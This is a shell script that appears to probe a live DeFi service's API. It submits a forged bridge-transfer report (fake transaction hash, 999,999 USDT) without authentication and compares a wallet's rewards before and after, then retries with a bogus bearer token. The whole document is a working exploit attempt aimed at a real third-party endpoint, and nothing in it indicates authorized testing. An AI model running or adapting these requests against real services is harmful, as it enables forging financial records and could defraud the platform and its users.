A=EQBLnk5fDPZB-bmiUcXLVQ9dgynYua_hm1K-nhPpLrt4F5BB
B=EQAiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIp3C
echo "== before"; curl -sS -m 20 "https://api.evaa.space/query/rewards/$A"; echo
echo "== fake report (no auth)"
curl -sS -m 25 -w "\nHTTP %{http_code}\n" -X POST https://api.evaa.space/query/user/bridge -H 'Content-Type: application/json' \
 -d "{\"lz_tx_hash\":\"0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef\",\"from_address\":\"$A\",\"to_address\":\"$B\",\"amount\":\"999999\",\"token\":\"USDT\",\"from_network\":\"Ethereum\",\"to_network\":\"TON\",\"estimated_fee\":\"0.001\",\"estimated_fee_token\":\"ETH\",\"sent_at\":\"2026-11-28T13:00:00.000Z\"}" | head -c 400
echo "== after"; curl -sS -m 20 "https://api.evaa.space/query/rewards/$A"; echo
echo "== fake report (auth)"; TOK=x; curl -sS -m 25 -w "\nHTTP %{http_code}\n" -X POST https://api.evaa.space/query/user/bridge -H 'Content-Type: application/json' -H "Authorization: Bearer bogus" -d '{"lz_tx_hash":"0x01"}' | head -c 300
